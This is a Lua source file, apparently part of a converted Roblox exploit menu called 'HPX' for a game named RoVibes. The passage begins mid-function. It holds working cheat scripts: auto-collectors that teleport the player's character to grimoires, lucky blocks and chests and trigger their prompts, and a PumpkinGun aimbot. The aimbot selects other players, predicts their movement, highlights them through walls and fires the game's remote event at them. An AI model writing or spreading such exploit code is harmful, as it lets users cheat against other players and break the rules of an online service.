				pos=info.pos
			end
			local params=RaycastParams.new()
			params.FilterType=Enum.RaycastFilterType.Exclude
			local excluded={char}
			if folder then table.insert(excluded,folder) end
			params.FilterDescendantsInstances=excluded
			params.IgnoreWater=false
			local hit=workspace:Raycast(pos+Vector3.new(0,55,0),Vector3.new(0,-130,0),params)
			local destination
			if hit and hit.Normal.Y>0.55 and hit.Material~=Enum.Material.Water then
				destination=hit.Position+Vector3.new(0,height(hum,root,char),0)
			else
				destination=pos+Vector3.new(0,3,0)
			end
			if valid(token) and move(char,root,destination) then
				app.Hops+=1
				nextScanUntil=now()+SCAN_SECONDS
				nextHop=now()+SCAN_SECONDS
				status("explore",string.format("Varrendo area %d/%d",spawnIndex-1,#spawnOrder))
				if app.Hops%10==1 then print("[HPX GRIM] Explorando area",app.Hops,"posicao",destination) end
				notify()
			end
		end
		local function begin(o,record,char,hum,root)
			app.Attempts+=1
			current={object=o,record=record,character=char,token=generation,started=now(),deadline=now()+4,moves=0,nextMove=0,lastPosition=record.part.Position}
			status("collect","Coletando "..record.name);notify()
		end
		local function collect(char,root)
			local c=current;if not c then return end
			if not valid(c.token)or c.character~=char then clearCurrent();return end
			local gone=c.removed or not belongs(c.object)
			if gone then
				if not c.removedAt then c.removedAt=now()end
				if not c.confirmed and now()-c.removedAt<.8 then status("confirming","Aguardando atualização do saldo");return end
				-- Observed removal is kept separate from a server inventory grant.
				if c.confirmed then app.LastCollected=c.record.name;status("collected","Coleta confirmada pelo progresso do jogo")
				elseif now()-c.started<=5 and(root.Position-c.lastPosition).Magnitude<12 then app.Observed+=1;app.LastCollected=c.record.name;status("observed","Item removido • aguardando confirmação do saldo")
				else status("waiting","Grimório saiu da região carregada")end
				clearCurrent();nextHop=now()+.4;notify();return
			end
			local part=c.record.part
			if not part or not part.Parent then clearCurrent();return end
			c.lastPosition=part.Position
			if c.confirmed then
				if now()-c.confirmedAt>.8 then c.record.retryAt=now()+3;clearCurrent();status("collected","Coleta confirmada pelo jogo");notify()end
				return
			end
			if now()>=c.deadline then
				c.record.failures+=1;c.record.retryAt=now()+math.min(30,4*2^math.min(3,c.record.failures-1))
				app.Unconfirmed+=1;clearCurrent();status("retry","Sem confirmação • procurando outro grimório");notify();return
			end
			if c.prompt and now()>=c.releaseAt then releasePrompt()end
			if now()>=c.nextMove and c.moves<3 then
				local offsets={Vector3.new(0,.5,0),Vector3.new(1,.5,0),Vector3.new(-1,.5,0)}
				c.moves+=1;c.nextMove=now()+1.1
				if move(char,root,part.Position+offsets[c.moves])then c.lastMove=now()end
				local prompt=c.record.prompt
				if prompt and prompt.Parent and prompt.Enabled and not c.prompt then
					local ok=pcall(function()prompt:InputHoldBegin()end)
					if ok then c.prompt=prompt;c.releaseAt=now()+math.clamp(prompt.HoldDuration+.15,.15,3.5)end
				end
			end
		end
		function app.Step()
			if not app.Alive or not app.Enabled then return end
			local actual=workspace:FindFirstChild(FOLDER)
			if actual~=folder then bind(actual) end
			local char,hum,root=character()
			if not char then clearCurrent();status("waiting","Aguardando personagem");return end
			if current then collect(char,root);return end
			if now()<nextScanUntil then nearest(root);return end
			local o,r=nearest(root)
			if o then begin(o,r,char,hum,root);collect(char,root)
			else explore(char,hum,root,generation) end
		end
		function app.SetEnabled(on)
			if not app.Alive or type(on)~="boolean" then return false end
			generation+=1;app.Enabled=on;clearCurrent();nextHop=0;nextScanUntil=0;visitsSinceExplore=0
			if on then shuffleSpawns();status("waiting","Procurando grimorios")
			else status("off","Desligado") end
			notify();return true
		end
		function app.Report()
			return {enabled=app.Enabled,confirmed=app.Confirmed,available=app.Available,hops=app.Hops,attempts=app.Attempts,status=app.Status}
		end
		function app.Shutdown()
			if not app.Alive then return end
			app.SetEnabled(false);app.Alive=false;disconnect(connections);disconnect(folderConnections)
			for o,r in pairs(records) do disconnect(r.connections);records[o]=nil end
			if worker and worker~=coroutine.running()then pcall(task.cancel,worker)end
			worker=nil;app.OnChanged=nil
		end
		connect(player.CharacterRemoving,function()generation+=1;clearCurrent()end)
		connect(player.CharacterAdded,function()generation+=1;clearCurrent();nextHop=now()+1 end)
		connect(workspace.ChildAdded,function(o)if o.Name==FOLDER then bind(o)end end)
		connect(workspace.ChildRemoved,function(o)if o==folder then bind(nil)end end)
		connect(player:GetAttributeChangedSignal("GrimoireHeld"),function()
			local value=tonumber(player:GetAttribute("GrimoireHeld"));local before=held;held=value
			if value and before and value>before and current and valid(current.token)and not current.confirmed then
				local char,_,root=character()
				if char==current.character and root and(root.Position-current.lastPosition).Magnitude<12 then
					current.confirmed=true;current.confirmedAt=now();app.Confirmed+=1;app.Earned+=value-before
					app.LastCollected=current.record.name;status("collected","Coleta confirmada");notify()
				end
			end
		end)
		bind(workspace:FindFirstChild(FOLDER))
		worker=task.spawn(function()
			while app.Alive do
				if app.Enabled then
					local ok,err=xpcall(app.Step,debug.traceback)
					if not ok then clearCurrent();errorRecord(err);nextHop=now()+3 end
				end
				task.wait(app.Enabled and .18 or .6)
			end
		end)
		return app
	end

	-- Interface existente: voxUp > RoVibes > CmdGrimorio
	local Players=game:GetService("Players")
	local UIS=game:GetService("UserInputService")
	local player=Players.LocalPlayer
	local gui=player:WaitForChild("PlayerGui")
	local button=script.Parent
	if not button:IsA("GuiButton") or button.Name~="CmdGrimorio" then
		warn("[HPX GRIM] Coloque este LocalScript dentro do CmdGrimorio")
		return
	end
	if type(_G.HPX_GrimParar)=="function" then pcall(_G.HPX_GrimParar) end
	-- Remove o painel antigo, se estiver presente.
	local antigo=gui:FindFirstChild("RoVibesAutoGrimorios")
	if antigo then
		local controle=antigo:FindFirstChild("Control")
		if controle and controle:IsA("BindableFunction") then
			pcall(function() controle:Invoke("shutdown") end)
		end
		if antigo.Parent then antigo:Destroy() end
	end
	local core=createCore({})
	local active=true
	local links={}
	local original=button.BackgroundColor3
	local GREEN=Color3.fromRGB(0,170,0)
	local function refresh()
		if button.Parent then button.BackgroundColor3=core.Enabled and GREEN or original end
	end
	local function toggle()
		if not active then return end
		core.SetEnabled(not core.Enabled)
		refresh()
		print("[HPX GRIM] "..(core.Enabled and "ATIVADO" or "DESATIVADO"))
	end
	local function link(signal,fn)links[#links+1]=signal:Connect(fn)end
	link(button.Executar.Event,toggle)
	local function shutdown()
		if not active then return end
		active=false
		core.Shutdown()
		button.BackgroundColor3=original
		for _,c in ipairs(links)do c:Disconnect()end
	end
	_G.HPX_GrimParar=shutdown
	link(button.Destroying,shutdown)
	refresh()
	print("[HPX GRIM] Pronto: CmdGrimorio + atalho configuravel, sem painel extra.")

end
local function GVTA_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogos.RoVibes.CmdLuckyBlock.AcaoLuckyBlock
    local script = Instance.new("LocalScript")
    script.Name = "AcaoLuckyBlock"
    script.Parent = Converted["_CmdLuckyBlock"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end


	local Players=game:GetService("Players")
	local UserInput=game:GetService("UserInputService")
	local Http=game:GetService("HttpService")
	local player=assert(Players.LocalPlayer,"Execute no cliente")
	local scope=type(getgenv)=="function" and getgenv() or _G
	local playerGui=player:WaitForChild("PlayerGui")
	local previous=playerGui:FindFirstChild("FrostznLucky")
	if previous then
		local control=previous:FindFirstChild("Control")
		if control and control:IsA("BindableFunction") then pcall(control.Invoke,control,"shutdown") end
		if previous.Parent then previous:Destroy() end
	end
	if scope.FrostznLucky and scope.FrostznLucky.Alive then pcall(scope.FrostznLucky.Shutdown) end
	local Config={Interval=.35,Settle=.65,RetryDelay=6,ScanInterval=5}
	local app={Alive=true,Enabled=false,Version="1.3",Token=0,Config=Config,Connections={}}
	scope.FrostznLucky=app
	local prompts,cooldown={},setmetatable({},{__mode="k"})
	local worker,scanTask,gui,button,originalButtonColor
	local activeColor=Color3.fromRGB(0,170,0)
	local function connect(signal,fn)
		local c=signal:Connect(function(...)if app.Alive then fn(...)end end)
		app.Connections[#app.Connections+1]=c;return c
	end
	local function updateButton()
		if button and button.Parent and originalButtonColor then
			button.BackgroundColor3=app.Enabled and activeColor or originalButtonColor
		end
	end
	local function normalize(name)return name:lower():gsub("[^%w]","")end
	local function live(p)return p.Parent~=nil and p:IsDescendantOf(workspace)end
	local function classify(prompt)
		if not prompt:IsA("ProximityPrompt") or not live(prompt) then return nil end
		local found,ancestor=nil,prompt.Parent
		while ancestor and ancestor~=workspace do
			if ancestor:IsA("Model") and ancestor:FindFirstChildOfClass("Humanoid") then return nil end
			local n=normalize(ancestor.Name)
			if n:find("npc",1,true) then return nil end
			-- Não confundir a pasta LuckyBlocksActive com um bloco individual.
			if not found and (ancestor:IsA("Model") or ancestor:IsA("BasePart")) and (n:find("luckyblock",1,true) or n:find("luckblock",1,true)) then found=ancestor end
			ancestor=ancestor.Parent
		end
		local text=normalize(prompt.Name.." "..prompt.ObjectText)
		if not found and (text:find("luckyblock",1,true) or text:find("luckblock",1,true)) then
			found=prompt:FindFirstAncestorOfClass("Model") or prompt.Parent
		end
		-- Ignora alvos de compra.
		local action=normalize(prompt.ActionText)
		if action:find("buy",1,true) or action:find("compr",1,true) or action:find("purchase",1,true) then return nil end
		return found
	end
	local function position(prompt)
		local parent=prompt.Parent
		if not parent then return nil end
		if parent:IsA("Attachment") then return parent.WorldPosition end
		if parent:IsA("BasePart") then return parent.Position end
		if parent:IsA("Model") then return parent:GetPivot().Position end
		return nil
	end
	local function register(obj)
		if obj:IsA("ProximityPrompt") then prompts[obj]=true end
	end
	local scanning=false
	function app.Scan()
		if scanning or not app.Alive then return end
		scanning=true
		pcall(function()
			local stack={workspace};local deadline=os.clock()+.002
			while #stack>0 and app.Alive do
				local node=table.remove(stack)
				local good,children=pcall(node.GetChildren,node)
				if good then for _,child in ipairs(children) do
						register(child);stack[#stack+1]=child
						if os.clock()>=deadline then task.wait();deadline=os.clock()+.002 end
					end end
			end
		end)
		scanning=false
	end
	local function character()
		local c=player.Character
		if not c then return end
		local h=c:FindFirstChildOfClass("Humanoid");local r=c:FindFirstChild("HumanoidRootPart")
		if h and r and h.Health>0 then return c,h,r end
	end
	local function running(token,c,h)return app.Alive and app.Enabled and app.Token==token and player.Character==c and h.Health>0 end
	local function pause(seconds,token,c,h)
		local untilTime=os.clock()+seconds
		repeat if not running(token,c,h) then return false end;task.wait(.05) until os.clock()>=untilTime
		return running(token,c,h)
	end
	local function closest(root)
		local best,dist=nil,math.huge
		local inspected=0
		for prompt in pairs(prompts) do
			if not live(prompt) then prompts[prompt]=nil
			elseif prompt.Enabled then
				local object=classify(prompt)
				local pos=object and position(prompt)
				if pos then
					if (cooldown[prompt] or 0)<=os.clock() and prompt.MaxActivationDistance>0 then
						local d=(root.Position-pos).Magnitude
						local last=app.LastPrompt
						-- Prefere qualquer outro bloco antes de repetir o anterior.
						if last==prompt then d+=1000000 end
						if d<dist then best={Prompt=prompt,Object=object,Position=pos};dist=d end
					end
				end
			end
			inspected+=1
			if inspected%128==0 then task.wait() end
		end
		return best
	end
	local function destination(c,h,r,data)
		local p=data.Position
		local difference=Vector3.new(r.Position.X-p.X,0,r.Position.Z-p.Z)
		local direction=difference.Magnitude>.1 and difference.Unit or Vector3.new(1,0,0)
		local radius=math.clamp(data.Prompt.MaxActivationDistance*.35,.2,2.5)
		local offset=p+direction*radius
		local params=RaycastParams.new();params.FilterType=Enum.RaycastFilterType.Exclude
		params.FilterDescendantsInstances={c,data.Object};params.RespectCanCollide=true
		local hit=workspace:Raycast(offset+Vector3.new(0,8,0),Vector3.new(0,-24,0),params)
		if hit then
			local height=h.HipHeight+r.Size.Y/2
			local leg=c:FindFirstChild("Left Leg")
			if h.RigType==Enum.HumanoidRigType.R6 and leg then height+=leg.Size.Y end
			local grounded=Vector3.new(offset.X,hit.Position.Y+height+.1,offset.Z)
			if (grounded-p).Magnitude<data.Prompt.MaxActivationDistance*.9 then return grounded end
		end
		return offset
	end
	local function attempt(data,token,c,h,r)
		local p=data.Prompt
		app.LastPrompt=p
		cooldown[p]=os.clock()+Config.RetryDelay
		pcall(function()
			if not running(token,c,h) or not live(p) or not p.Enabled then return end
			h:Move(Vector3.zero);h:MoveTo(r.Position)
			r.AssemblyLinearVelocity=Vector3.zero;r.AssemblyAngularVelocity=Vector3.zero
			local to=destination(c,h,r,data)
			local look=Vector3.new(data.Position.X,to.Y,data.Position.Z)
			r.CFrame=(look-to).Magnitude>.01 and CFrame.lookAt(to,look) or CFrame.new(to)
			-- Apenas teleporta; a interacao com a lucky fica por conta do jogador.
			pause(Config.Settle,token,c,h)
		end)
		cooldown[p]=os.clock()+Config.RetryDelay
	end
	function app.SetEnabled(enabled)
		app.Enabled=enabled==true;app.Token+=1
		if not app.Enabled then local _,h,r=character();if h then h:Move(Vector3.zero);h:MoveTo(r.Position) end end
		updateButton()
	end
	function app.Shutdown()
		if not app.Alive then return end
		app.SetEnabled(false);app.Alive=false
		for _,c in ipairs(app.Connections) do c:Disconnect() end;table.clear(app.Connections)
		if gui then gui:Destroy() end
		if scope.FrostznLucky==app then scope.FrostznLucky=nil end
	end
	local function create(class,properties,parent)
		local o=Instance.new(class);for k,v in pairs(properties)do o[k]=v end;o.Parent=parent;return o
	end
	local function findLuckButton()
		local scriptObject=script
		if scriptObject and scriptObject.Parent and scriptObject.Parent:IsA("GuiButton") then
			return scriptObject.Parent
		end
		for _,obj in ipairs(playerGui:GetDescendants()) do
			if obj.Name=="CmdLuckyBlock" and obj:IsA("GuiButton") then return obj end
		end
	end
	button=findLuckButton()
	if button then
		originalButtonColor=button.BackgroundColor3
		button:SetAttribute("FrostznLuckyStatus",nil)
	end

	gui=create("ScreenGui",{Name="FrostznLucky",ResetOnSpawn=false,DisplayOrder=1400000,ZIndexBehavior=Enum.ZIndexBehavior.Sibling},playerGui)
	local control=create("BindableFunction",{Name="Control"},gui)
	control.OnInvoke=function(command,value)
		if command=="enabled" then app.SetEnabled(value);return app.Enabled
		elseif command=="scan" then app.Scan();return true
		elseif command=="shutdown" then app.Shutdown();return true end
	end
	if button then
		connect(button.Executar.Event,function()
	        app.SetEnabled(not app.Enabled)
		end)
		connect(button.Destroying,app.Shutdown)
	end
	local scriptObject=script
	if scriptObject then connect(scriptObject.Destroying,app.Shutdown) end
	connect(workspace.DescendantAdded,register)
	connect(workspace.DescendantRemoving,function(obj)prompts[obj]=nil end)
	connect(player.CharacterRemoving,function()app.Token+=1 end)
	function app.Show()return app.Alive end
	updateButton()
	scanTask=task.spawn(function()
		while app.Alive do
	        if app.Enabled then app.Scan() end
	        local untilTime=os.clock()+(app.Enabled and Config.ScanInterval or 1.5)
	        repeat task.wait(.25) until not app.Alive or os.clock()>=untilTime
	    end
	end)
	worker=task.spawn(function()
		while app.Alive do
			pcall(function()
				if app.Enabled then
					local c,h,r=character()
					if c then
						local token=app.Token
						local ok,data=pcall(closest,r)
						if ok and data and running(token,c,h) then attempt(data,token,c,h,r) end
					end
				end
			end)
			task.wait(Config.Interval)
		end
	end)
	return app

end
local function HTYIU_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogos.RoVibes.CmdBau.AcaoBau
    local script = Instance.new("LocalScript")
    script.Name = "AcaoBau"
    script.Parent = Converted["_CmdBau"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end


	local Players=game:GetService("Players")
	local UserInput=game:GetService("UserInputService")
	local Http=game:GetService("HttpService")
	local player=assert(Players.LocalPlayer,"Execute no cliente")
	local scope=type(getgenv)=="function" and getgenv() or _G
	local playerGui=player:WaitForChild("PlayerGui")
	local previous=playerGui:FindFirstChild("HPXBau")
	if previous then
		local control=previous:FindFirstChild("Control")
		if control and control:IsA("BindableFunction") then pcall(control.Invoke,control,"shutdown") end
		if previous.Parent then previous:Destroy() end
	end
	if scope.HPXBau and scope.HPXBau.Alive then pcall(scope.HPXBau.Shutdown) end
	local Config={Interval=.35,Settle=.65,RetryDelay=6,ScanInterval=5}
	local app={Alive=true,Enabled=false,Version="1.3",Token=0,Config=Config,Connections={}}
	scope.HPXBau=app
	local prompts,cooldown={},setmetatable({},{__mode="k"})
	local worker,scanTask,gui,button,originalButtonColor
	local activeColor=Color3.fromRGB(0,170,0)
	local function connect(signal,fn)
		local c=signal:Connect(function(...)if app.Alive then fn(...)end end)
		app.Connections[#app.Connections+1]=c;return c
	end
	local function updateButton()
		if button and button.Parent and originalButtonColor then
			button.BackgroundColor3=app.Enabled and activeColor or originalButtonColor
		end
	end
	local function normalize(name)return name:lower():gsub("[^%w]","")end
	local function live(p)return p.Parent~=nil and p:IsDescendantOf(workspace)end
	local function classify(prompt)
		if not prompt:IsA("ProximityPrompt") or not live(prompt) then return nil end
		local found,ancestor=nil,prompt.Parent
		while ancestor and ancestor~=workspace do
			if ancestor:IsA("Model") and ancestor:FindFirstChildOfClass("Humanoid") then return nil end
			local n=normalize(ancestor.Name)
			if n:find("npc",1,true) then return nil end
			-- Não confundir a pasta LuckyBlocksActive com um bloco individual.
			if not found and (ancestor:IsA("Model") or ancestor:IsA("BasePart")) and (n:find("luckyblock",1,true) or n:find("luckblock",1,true)) then found=ancestor end
			ancestor=ancestor.Parent
		end
		local text=normalize(prompt.Name.." "..prompt.ObjectText)
		if not found and (text:find("luckyblock",1,true) or text:find("luckblock",1,true)) then
			found=prompt:FindFirstAncestorOfClass("Model") or prompt.Parent
		end
		-- Ignora alvos de compra.
		local action=normalize(prompt.ActionText)
		if action:find("buy",1,true) or action:find("compr",1,true) or action:find("purchase",1,true) then return nil end
		return found
	end
	local function position(prompt)
		local parent=prompt.Parent
		if not parent then return nil end
		if parent:IsA("Attachment") then return parent.WorldPosition end
		if parent:IsA("BasePart") then return parent.Position end
		if parent:IsA("Model") then return parent:GetPivot().Position end
		return nil
	end
	local function register(obj)
		if obj:IsA("ProximityPrompt") then prompts[obj]=true end
	end
	local scanning=false
	function app.Scan()
		if scanning or not app.Alive then return end
		scanning=true
		pcall(function()
			local stack={workspace};local deadline=os.clock()+.002
			while #stack>0 and app.Alive do
				local node=table.remove(stack)
				local good,children=pcall(node.GetChildren,node)
				if good then for _,child in ipairs(children) do
						register(child);stack[#stack+1]=child
						if os.clock()>=deadline then task.wait();deadline=os.clock()+.002 end
					end end
			end
		end)
		scanning=false
	end
	local function character()
		local c=player.Character
		if not c then return end
		local h=c:FindFirstChildOfClass("Humanoid");local r=c:FindFirstChild("HumanoidRootPart")
		if h and r and h.Health>0 then return c,h,r end
	end
	local function running(token,c,h)return app.Alive and app.Enabled and app.Token==token and player.Character==c and h.Health>0 end
	local function pause(seconds,token,c,h)
		local untilTime=os.clock()+seconds
		repeat if not running(token,c,h) then return false end;task.wait(.05) until os.clock()>=untilTime
		return running(token,c,h)
	end
	local function closest(root)
		local best,dist=nil,math.huge
		local inspected=0
		for prompt in pairs(prompts) do
			if not live(prompt) then prompts[prompt]=nil
			elseif prompt.Enabled then
				local object=classify(prompt)
				local pos=object and position(prompt)
				if pos then
					if (cooldown[prompt] or 0)<=os.clock() and prompt.MaxActivationDistance>0 then
						local d=(root.Position-pos).Magnitude
						local last=app.LastPrompt
						-- Prefere qualquer outro bloco antes de repetir o anterior.
						if last==prompt then d+=1000000 end
						if d<dist then best={Prompt=prompt,Object=object,Position=pos};dist=d end
					end
				end
			end
			inspected+=1
			if inspected%128==0 then task.wait() end
		end
		return best
	end
	local function destination(c,h,r,data)
		local p=data.Position
		local difference=Vector3.new(r.Position.X-p.X,0,r.Position.Z-p.Z)
		local direction=difference.Magnitude>.1 and difference.Unit or Vector3.new(1,0,0)
		local radius=math.clamp(data.Prompt.MaxActivationDistance*.35,.2,2.5)
		local offset=p+direction*radius
		local params=RaycastParams.new();params.FilterType=Enum.RaycastFilterType.Exclude
		params.FilterDescendantsInstances={c,data.Object};params.RespectCanCollide=true
		local hit=workspace:Raycast(offset+Vector3.new(0,8,0),Vector3.new(0,-24,0),params)
		if hit then
			local height=h.HipHeight+r.Size.Y/2
			local leg=c:FindFirstChild("Left Leg")
			if h.RigType==Enum.HumanoidRigType.R6 and leg then height+=leg.Size.Y end
			local grounded=Vector3.new(offset.X,hit.Position.Y+height+.1,offset.Z)
			if (grounded-p).Magnitude<data.Prompt.MaxActivationDistance*.9 then return grounded end
		end
		return offset
	end
	local function attempt(data,token,c,h,r)
		local p=data.Prompt
		app.LastPrompt=p
		cooldown[p]=os.clock()+Config.RetryDelay
		pcall(function()
			if not running(token,c,h) or not live(p) or not p.Enabled then return end
			h:Move(Vector3.zero);h:MoveTo(r.Position)
			r.AssemblyLinearVelocity=Vector3.zero;r.AssemblyAngularVelocity=Vector3.zero
			local to=destination(c,h,r,data)
			local look=Vector3.new(data.Position.X,to.Y,data.Position.Z)
			r.CFrame=(look-to).Magnitude>.01 and CFrame.lookAt(to,look) or CFrame.new(to)
			-- Apenas teleporta; a interacao com a lucky fica por conta do jogador.
			pause(Config.Settle,token,c,h)
		end)
		cooldown[p]=os.clock()+Config.RetryDelay
	end
	function app.SetEnabled(enabled)
		app.Enabled=enabled==true;app.Token+=1
		if not app.Enabled then local _,h,r=character();if h then h:Move(Vector3.zero);h:MoveTo(r.Position) end end
		updateButton()
	end
	function app.Shutdown()
		if not app.Alive then return end
		app.SetEnabled(false);app.Alive=false
		for _,c in ipairs(app.Connections) do c:Disconnect() end;table.clear(app.Connections)
		if gui then gui:Destroy() end
		if scope.HPXBau==app then scope.HPXBau=nil end
	end
	local function create(class,properties,parent)
		local o=Instance.new(class);for k,v in pairs(properties)do o[k]=v end;o.Parent=parent;return o
	end
	local function findLuckButton()
		local scriptObject=script
		if scriptObject and scriptObject.Parent and scriptObject.Parent:IsA("GuiButton") then
			return scriptObject.Parent
		end
		for _,obj in ipairs(playerGui:GetDescendants()) do
			if obj.Name=="CmdBau" and obj:IsA("GuiButton") then return obj end
		end
	end
	button=findLuckButton()
	if button then
		originalButtonColor=button.BackgroundColor3
		button:SetAttribute("HPXBauStatus",nil)
	end

	gui=create("ScreenGui",{Name="HPXBau",ResetOnSpawn=false,DisplayOrder=1400000,ZIndexBehavior=Enum.ZIndexBehavior.Sibling},playerGui)
	local control=create("BindableFunction",{Name="Control"},gui)
	control.OnInvoke=function(command,value)
		if command=="enabled" then app.SetEnabled(value);return app.Enabled
		elseif command=="scan" then app.Scan();return true
		elseif command=="shutdown" then app.Shutdown();return true end
	end
	if button then
		connect(button.Executar.Event,function()
	        app.SetEnabled(not app.Enabled)
		end)
		connect(button.Destroying,app.Shutdown)
	end
	local scriptObject=script
	if scriptObject then connect(scriptObject.Destroying,app.Shutdown) end
	connect(workspace.DescendantAdded,register)
	connect(workspace.DescendantRemoving,function(obj)prompts[obj]=nil end)
	connect(player.CharacterRemoving,function()app.Token+=1 end)
	function app.Show()return app.Alive end
	updateButton()
	scanTask=task.spawn(function()
		while app.Alive do
	        if app.Enabled then app.Scan() end
	        local untilTime=os.clock()+(app.Enabled and Config.ScanInterval or 1.5)
	        repeat task.wait(.25) until not app.Alive or os.clock()>=untilTime
	    end
	end)
	worker=task.spawn(function()
		while app.Alive do
			pcall(function()
				if app.Enabled then
					local c,h,r=character()
					if c then
						local token=app.Token
						local ok,data=pcall(closest,r)
						if ok and data and running(token,c,h) then attempt(data,token,c,h,r) end
					end
				end
			end)
			task.wait(Config.Interval)
		end
	end)
	-- Nao inicia movimento automaticamente: use LuckButton ou a tecla configurada.
	return app

end
local function BAWLOL_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Jogos.RoVibes.CmdPumpkin.AcaoPumpkin
    local script = Instance.new("LocalScript")
    script.Name = "AcaoPumpkin"
    script.Parent = Converted["_CmdPumpkin"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- LocalScript para ficar dentro de PumpkinGunButton.
	-- O botao ativa/desativa o aimbot e o keybutton permite definir um atalho.

	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local RunService = game:GetService("RunService")
	local UserInputService = game:GetService("UserInputService")

	local button = script.Parent
	local player = assert(Players.LocalPlayer, "Execute no cliente Roblox")
	local env = type(getgenv) == "function" and getgenv() or _G

	if type(env.RoVibesAimPanel) == "table" and type(env.RoVibesAimPanel.Shutdown) == "function" then
		pcall(env.RoVibesAimPanel.Shutdown)
		env.RoVibesAimPanel = nil
	end

	_G.HPX_Atalhos = _G.HPX_Atalhos or {}
	local OWNER = "PumpkinGunAimbot"
	local CONFIG = {
		AimInterval = 0.1,
		ProjectileTravel = 0.1,
		ShotCooldown = 0.25,
	}

	local state = {
		alive = true,
		active = false,
		featureConns = {},
		touchPosition = nil,
		touchAt = 0,
		aimClock = 0,
		lastShot = -math.huge,
	}


	local originalColor = button.BackgroundColor3
	local activeColor = Color3.fromRGB(0, 170, 0)

	local activeState = env.RoVibesPumpkinAimbotActive == true
	local capturingKey = false

	local function connectFeature(signal, callback)
		local connection = signal:Connect(callback)
		state.featureConns[#state.featureConns + 1] = connection
		return connection
	end

	local function disconnectFeatures()
		for _, connection in ipairs(state.featureConns) do
			pcall(function()
				connection:Disconnect()
			end)
		end
		table.clear(state.featureConns)
	end

	local function pumpkinRemote()
		local features = ReplicatedStorage:FindFirstChild("Features")
		local gun = features and features:FindFirstChild("PumpkinGun")
		local remotes = gun and gun:FindFirstChild("Remotes")
		local action = remotes and remotes:FindFirstChild("Action")
		return action and action:IsA("RemoteEvent") and action or nil
	end

	local function heldGun()
		local character = player.Character
		local tool = character and character:FindFirstChild("PumpkinGun")
		return tool and tool:IsA("Tool") and tool or nil
	end

	local function targetPart(character)
		return character and (
			character:FindFirstChild("UpperTorso")
				or character:FindFirstChild("Torso")
				or character:FindFirstChild("HumanoidRootPart")
		)
	end

	local function cursor(camera)
		if UserInputService.TouchEnabled and state.touchPosition and os.clock() - state.touchAt < 0.3 then
			return state.touchPosition
		end
		return UserInputService.MouseEnabled and UserInputService:GetMouseLocation() or camera.ViewportSize * 0.5
	end

	local function chooseTarget()
		local camera = workspace.CurrentCamera
		if not camera then
			return nil
		end

		local mouse = cursor(camera)
		local chosen, distance = nil, math.huge
		for _, other in ipairs(Players:GetPlayers()) do
			if other ~= player and other.Character then
				local humanoid = other.Character:FindFirstChildOfClass("Humanoid")
				local part = targetPart(other.Character)
				if part and humanoid and humanoid.Health > 0 then
					local point, visible = camera:WorldToViewportPoint(part.Position)
					if visible and point.Z > 0 then
						local offset = (Vector2.new(point.X, point.Y) - mouse).Magnitude
						if offset < distance then
							chosen, distance = other, offset
						end
					end
				end
			end
		end
		return chosen
	end

	local function predict(other)
		local character = other and other.Character
		local part = targetPart(character)
		if not part then
			return nil
		end

		local rootPart = character:FindFirstChild("HumanoidRootPart") or part
		local velocity = rootPart.AssemblyLinearVelocity
		return part.Position + Vector3.new(
			velocity.X,
			math.clamp(velocity.Y, -20, 20) * 0.5,
			velocity.Z
		) * CONFIG.ProjectileTravel
	end

	local function clearMark()
		if state.mark then
			state.mark:Destroy()
			state.mark = nil
		end
		state.marked = nil
	end

	local function mark(other)
		if other == state.marked and state.mark and state.mark.Parent and state.mark.Adornee == other.Character then
			return
		end

		clearMark()
		if not other or not other.Character then
			return
		end

		state.marked = other
		state.mark = Instance.new("Highlight")
		state.mark.Name = "HPXPumpkinTarget"
		state.mark.Adornee = other.Character
		state.mark.FillColor = Color3.new(1, 1, 1)
		state.mark.FillTransparency = 0.55
		state.mark.OutlineColor = Color3.new(1, 1, 1)
		state.mark.OutlineTransparency = 0
		state.mark.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
		state.mark.Parent = workspace
	end

	local function shoot()
		if not state.alive or not state.active or not heldGun() then
			return
		end
		if os.clock() - state.lastShot < CONFIG.ShotCooldown then
			return
		end

		local action = pumpkinRemote()
		if not action then
			warn("[HPX PumpkinGun] Remote da PumpkinGun nao encontrado")
			return
		end

		local target = chooseTarget()
		local point = target and predict(target)
		if not point then
			return
		end

		local ok, err = pcall(function()
			action:FireServer("Fire", point, 1)
		end)
		if ok then
			state.lastShot = os.clock()
		else
			warn("[HPX PumpkinGun] Falha no disparo: " .. tostring(err))
		end
	end

	local function bindTool(tool)
		if not tool or not tool:IsA("Tool") or tool.Name ~= "PumpkinGun" then
			return
		end
		connectFeature(tool.Activated, shoot)
		connectFeature(tool.Unequipped, clearMark)
	end

	local function watchCharacter(character)
		if not character then
			return
		end
		connectFeature(character.ChildAdded, bindTool)
		bindTool(character:FindFirstChild("PumpkinGun"))
	end

	local function setButton(active)
		button.BackgroundColor3 = active and activeColor or originalColor
		button:SetAttribute("HPXPumpkinAimbotActive", active)
	end

	local function setActive(active)
		disconnectFeatures()
		clearMark()
		activeState = active == true
		state.active = activeState
		state.aimClock = 0
		env.RoVibesPumpkinAimbotActive = activeState

		if activeState then
			connectFeature(player.CharacterAdded, watchCharacter)
			watchCharacter(player.Character)
			connectFeature(UserInputService.TouchStarted, function(touch, processed)
				if not processed then
					state.touchPosition = Vector2.new(touch.Position.X, touch.Position.Y)
					state.touchAt = os.clock()
				end
			end)
			connectFeature(UserInputService.TouchMoved, function(touch)
				state.touchPosition = Vector2.new(touch.Position.X, touch.Position.Y)
				state.touchAt = os.clock()
			end)
			connectFeature(RunService.RenderStepped, function(deltaTime)
				state.aimClock += deltaTime
				if state.aimClock < CONFIG.AimInterval then
					return
				end
				state.aimClock = 0
				if heldGun() then
					mark(chooseTarget())
				else
					clearMark()
				end
			end)
		end

		setButton(activeState)
	end

	local function shutdown()
		if not state.alive then
			return
		end
		state.alive = false
		setActive(false)
		clearMark()

	end

	button.Activated:Connect(function()
		if not capturingKey then
			setActive(not activeState)
		end
	end)

	button.Destroying:Connect(shutdown)
	setActive(activeState)

end
